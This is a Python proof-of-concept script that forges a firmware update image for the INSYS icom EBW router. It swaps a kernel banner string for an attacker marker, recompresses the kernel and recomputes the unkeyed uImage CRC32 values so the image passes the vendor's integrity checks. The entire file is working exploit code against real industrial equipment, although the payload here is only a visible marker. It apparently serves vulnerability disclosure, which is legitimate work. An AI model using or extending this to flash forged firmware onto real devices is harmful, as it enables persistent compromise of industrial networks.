#!/usr/bin/env python3
"""Forge a 'system' update image for the INSYS icom EBW from the vendor image.

usage: python3 -I forge_image.py <vendor system_EBW_2.12.22> <out forged_system_uImage> [marker]

What an attacker does after editing the image: nothing but recomputing the two keyless CRC32
values of the uImage header.  The kernel banner string (same length) is replaced as a visible
marker of attacker control; the gzip stream is re-created (its own CRC32/ISIZE trailer is
recomputed by gzip).  No secret is needed.
"""
import gzip
import hashlib
import io
import struct
import sys
import zlib

OLD = b"(user@morossdk)"


def fix_uimage_crcs(blob):
    """Vendor mkimage layout: magic@0 hcrc@4 time@8 size@12 load@16 ep@20 dcrc@24 name@32."""
    out = bytearray(blob)
    out[4:8] = b"\0" * 4
    out[12:16] = (len(blob) - 64).to_bytes(4, "big")
    out[24:28] = zlib.crc32(blob[64:]).to_bytes(4, "big")
    out[4:8] = zlib.crc32(out[:64]).to_bytes(4, "big")
    return bytes(out)


def describe(tag, blob):
    be = lambda a, b: int.from_bytes(blob[a:b], "big")
    print(f"{tag}: len={len(blob)} md5={hashlib.md5(blob).hexdigest()} "
          f"sha256={hashlib.sha256(blob).hexdigest()}")
    print(f"  name={blob[32:64].rstrip(bytes(1)).decode()!r} size={be(12, 16)} "
          f"hcrc={blob[4:8].hex()} dcrc={blob[24:28].hex()}")
    print("  header[0:64] =", blob[:64].hex())


def main():
    src, dst = sys.argv[1], sys.argv[2]
    marker = (sys.argv[3].encode() if len(sys.argv) > 3 else b"(pwned@lab.poc)")
    assert len(marker) == len(OLD)
    img = open(src, "rb").read()
    describe("vendor", img)
    raw = gzip.decompress(img[64:])
    print(f"  marker string occurs {raw.count(OLD)}x in the uncompressed kernel Image "
          f"(banner + saved copy); all are replaced")
    forged_kernel = raw.replace(OLD, marker)
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", compresslevel=6, mtime=0) as gz:
        gz.write(forged_kernel)
    out = fix_uimage_crcs(img[:64] + buf.getvalue())
    describe("forged", out)
    # self-check: the forged image is self-consistent
    hcrc, dcrc = zlib.crc32(out[:4] + b"\0" * 4 + out[8:64]), zlib.crc32(out[64:])
    assert out[4:8] == hcrc.to_bytes(4, "big") and out[24:28] == dcrc.to_bytes(4, "big")
    assert struct.unpack(">I", out[12:16])[0] == len(out) - 64
    assert marker in gzip.decompress(out[64:])
    with open(dst, "wb") as fh:
        fh.write(out)
    print("written", dst)


if __name__ == "__main__":
    main()
